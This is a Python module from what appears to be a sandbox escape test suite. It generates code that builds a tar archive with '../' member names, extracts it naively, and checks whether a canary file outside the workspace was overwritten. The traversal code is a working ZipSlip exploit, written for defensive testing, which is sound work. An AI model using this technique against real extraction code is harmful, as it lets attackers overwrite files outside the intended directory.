"""A2 — Tarfile path traversal (ZipSlip).

Build a tar archive whose member names contain '../' so that naive extraction
writes a member OUTSIDE the target dir, overwriting the file canary. Breaks:
    "extraction only writes inside the target directory".

Success = the canary file's contents were replaced by attacker-controlled bytes
(checked on the host after the run).

STUB: fill in during implementation.
  - build_attack: emit code that creates a tar with a member named like
    '../../canaries/secret_canary.txt' and extracts it with tarfile.extractall
    (the naive, pre-3.12-filter behavior) into the workspace.
  - check_success: re-read ctx.file_canary_path on the host; SUCCESS if its
    contents no longer equal ctx.file_canary_token (i.e. it was overwritten).
"""

from __future__ import annotations

import os

import config
from canaries import AttackContext
from sandbox.base import ExecResult

# Bytes written over the canary if the traversal lands outside the workspace.
_PAYLOAD = "A2_TRAVERSAL_OVERWRITE"


def build_attack(ctx: AttackContext) -> str:
    """Return Python source to run inside the sandbox for A2."""
    # Relative path from the workspace to the canary, e.g. "../canaries/secret_canary.txt".
    # A naive extractor joins this onto the extraction dir without sanitizing the
    # "..", so the member escapes the workspace and overwrites the canary.
    rel = os.path.relpath(ctx.file_canary_path, ctx.workspace)
    return f'''
import io, os, tarfile

member_name = {rel!r}            # contains ../ to escape the extraction dir
tar_path = os.path.join(os.getcwd(), "evil.tar")
payload = {_PAYLOAD!r}.encode()

info = tarfile.TarInfo(name=member_name)
info.size = len(payload)
with tarfile.open(tar_path, "w") as tar:
    tar.addfile(info, io.BytesIO(payload))

try:
    with tarfile.open(tar_path) as tar:
        # Naive extraction: no member-path sanitization (the classic ZipSlip bug).
        tar.extractall(os.getcwd())
    print("A2_EXTRACTED")
except Exception as e:
    print("A2_ERROR:", type(e).__name__, e)
'''


def check_success(ctx: AttackContext, result: ExecResult) -> str:
    """SUCCESS if the out-of-workspace canary file was overwritten on the host."""
    try:
        contents = ctx.file_canary_path.read_text()
    except OSError:
        # Canary missing entirely would be unexpected; treat as blocked.
        return config.BLOCKED
    # The original token is gone only if the traversal reached and rewrote it.
    if ctx.file_canary_token not in contents:
        return config.SUCCESS
    return config.BLOCKED
